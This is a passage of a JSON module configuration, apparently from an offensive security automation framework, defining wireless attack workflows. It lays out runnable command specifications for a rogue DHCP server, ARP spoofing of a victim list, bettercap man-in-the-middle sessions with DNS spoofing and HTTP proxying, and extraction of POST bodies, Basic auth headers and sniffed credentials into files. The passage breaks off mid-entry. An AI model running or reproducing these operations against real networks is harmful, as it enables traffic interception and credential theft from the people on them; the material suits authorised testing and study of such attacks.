              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "portal_report.py",
            "--in",
            "{artifacts}/portal/",
            "--out",
            "{artifacts}/portal_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bypass Method Dedup",
          "label": "Bypass Method Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_captive_portal_bypass_method_dedup_sort.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "portal_dns",
              "type": "text",
              "required": false,
              "default": "",
              "help": "portal_dns"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/portal/methods.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.rogue-dhcp",
      "phase": "wireless",
      "label": "ROGUE DHCP",
      "summary": "Rogue DHCP and ARP spoofing on wireless segments",
      "risk": "R3",
      "noise": "high",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        },
        {
          "key": "gw",
          "type": "target",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Dhcp Discover Send",
          "label": "Dhcp Discover Send",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_dhcp_discover_send_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "dhcp_discover.py",
            "--iface",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dhcp Offer Sniff",
          "label": "Dhcp Offer Sniff",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_dhcp_offer_sniff_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-c",
            "20",
            "udp port 67 or udp port 68"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dhcp Server Extract",
          "label": "Dhcp Server Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_dhcp_server_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-i",
            "{iface}",
            "-Y",
            "dhcp.type==2",
            "-T",
            "fields",
            "-e",
            "ip.src",
            "-e",
            "dhcp.option.router",
            "-c",
            "10"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rogue Dhcp Offer Send",
          "label": "Rogue Dhcp Offer Send",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_rogue_dhcp_offer_send_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "rogue_dhcp.py",
            "--iface",
            "{iface}",
            "--range",
            "10.0.9.100,10.0.9.200",
            "--gw",
            "10.0.9.1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Segment Host Discover",
          "label": "Segment Host Discover",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_segment_host_discover_arp_scan.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "arp-scan",
          "args": [
            "--interface",
            "{iface}",
            "--localnet"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Arp Spoof Gw Pivot",
          "label": "Arp Spoof Gw Pivot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_arp_spoof_gw_pivot_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "arp_spoof.py",
            "--iface",
            "{iface}",
            "--gw",
            "{gw}",
            "--victims",
            "{artifacts}/rd/victims.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Arp Poison Confirm",
          "label": "Arp Poison Confirm",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_arp_poison_confirm_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-c",
            "30",
            "arp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rogue Dhcp Serve Start",
          "label": "Rogue Dhcp Serve Start",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_rogue_dhcp_serve_start_dnsmasq.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "dnsmasq",
          "args": [
            "-C",
            "{artifacts}/rd/dnsmasq.conf",
            "-d",
            "--no-daemon"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Forward Divert Rule",
          "label": "Forward Divert Rule",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_forward_divert_rule_iptables.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "iptables",
          "args": [
            "-A",
            "FORWARD",
            "-i",
            "{iface}",
            "-j",
            "ACCEPT"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Multiple Dhcp Server Hunt",
          "label": "Multiple Dhcp Server Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_multiple_dhcp_server_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "offer|ack",
            "{artifacts}/rd/dhcp_capture.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dhcp Server Dedup",
          "label": "Dhcp Server Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_dhcp_server_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/rd/servers.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dhcp Offer Count",
          "label": "Dhcp Offer Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_dhcp_offer_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/rd/servers.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rd Capture Verify",
          "label": "Rd Capture Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_rd_capture_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/rd/dhcp_capture.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rd Evidence Hash",
          "label": "Rd Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_rd_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/rd/dhcp_capture.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cred Sniff From Pivot",
          "label": "Cred Sniff From Pivot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_cred_sniff_from_pivot_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "cred_sniff.py",
            "--iface",
            "{iface}",
            "--out",
            "{artifacts}/rd/creds.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rd Report Build",
          "label": "Rd Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_rd_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "rd_report.py",
            "--in",
            "{artifacts}/rd/",
            "--out",
            "{artifacts}/rd_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Victim List Review",
          "label": "Victim List Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_rogue_dhcp_victim_list_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/rd/victims.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.wifi-mitm",
      "phase": "wireless",
      "label": "WIFI MITM",
      "summary": "Wireless man in the middle with traffic and credential capture",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        },
        {
          "key": "gw",
          "type": "target",
          "required": true
        },
        {
          "key": "domain",
          "type": "domain",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Full Mitm Session Start",
          "label": "Full Mitm Session Start",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_full_mitm_session_start_bettercap.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "bettercap",
          "args": [
            "-iface",
            "{iface}",
            "-eval",
            "set arp.spoof.internal true; arp.spoof on; net.sniff on"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Http Sniff Only Run",
          "label": "Http Sniff Only Run",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_http_sniff_only_run_bettercap.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "bettercap",
          "args": [
            "-iface",
            "{iface}",
            "-eval",
            "set net.sniff.http true; net.sniff on; http.proxy on"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dns Spoof Enable",
          "label": "Dns Spoof Enable",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_dns_spoof_enable_bettercap.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "bettercap",
          "args": [
            "-iface",
            "{iface}",
            "-eval",
            "set dns.spoof.domains {domain}; dns.spoof on"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mitm Traffic Capture",
          "label": "Mitm Traffic Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_mitm_traffic_capture_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-w",
            "{artifacts}/mitm/mitm.pcap",
            "-c",
            "5000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Http Cred Extract",
          "label": "Http Cred Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_http_cred_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/mitm/mitm.pcap",
            "-Y",
            "http.request.method==POST",
            "-T",
            "fields",
            "-e",
            "http.file_data"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dns Query Extract",
          "label": "Dns Query Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_dns_query_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/mitm/mitm.pcap",
            "-Y",
            "dns",
            "-T",
            "fields",
            "-e",
            "dns.qry.name",
            "-c",
            "200"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Basic Auth Hunt",
          "label": "Basic Auth Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_basic_auth_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-a",
            "-oE",
            "Authorization: Basic [A-Za-z0-9+/=]+",
            "{artifacts}/mitm/http.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pcap Cred Parse",
          "label": "Pcap Cred Parse",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_pcap_cred_parse_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "pcap_creds.py",
            "--in",
            "{artifacts}/mitm/mitm.pcap",
            "--out",
            "{artifacts}/mitm/creds.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dns Query Dedup",
          "label": "Dns Query Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_dns_query_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/mitm/dns_queries.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cred Hit Count",
          "label": "Cred Hit Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_cred_hit_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/mitm/creds.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mitm Cap Verify",
          "label": "Mitm Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_mitm_cap_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/mitm/mitm.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mitm Evidence Hash",
          "label": "Mitm Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_mitm_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/mitm/creds.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Spoofed Host Enumerate",
          "label": "Spoofed Host Enumerate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_spoofed_host_enumerate_arp_scan.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "arp-scan",
          "args": [
            "--interface",
            "{iface}",
            "--localnet"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Traffic Divert Confirm",
          "label": "Traffic Divert Confirm",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_traffic_divert_confirm_iptables.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "iptables",
          "args": [
            "-L",
            "FORWARD",
            "-n",
            "-v"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mitm Report Build",
          "label": "Mitm Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_mitm_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "mitm_report.py",
            "--in",
            "{artifacts}/mitm/creds.json",
            "--out",
            "{artifacts}/mitm_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Sniffed Cred Review",
          "label": "Sniffed Cred Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wifi_mitm_sniffed_cred_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "gw",
              "type": "text",
              "required": false,
              "default": "",
              "help": "gw"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/mitm/creds.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.packet-analysis",
      "phase": "wireless",
      "label": "PACKET ANALYSIS",
      "summary": "Deep 802.11 frame analysis for security assessment",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "pcap",
          "type": "file",
          "required": false,
          "default": "{artifacts}/cap/full_band-01.cap"
        }
      ],
      "operations": [
        {
          "name": "Beacon Frame Stats",
          "label": "Beacon Frame Stats",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_beacon_frame_stats_tshark.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{pcap}",
            "-Y",
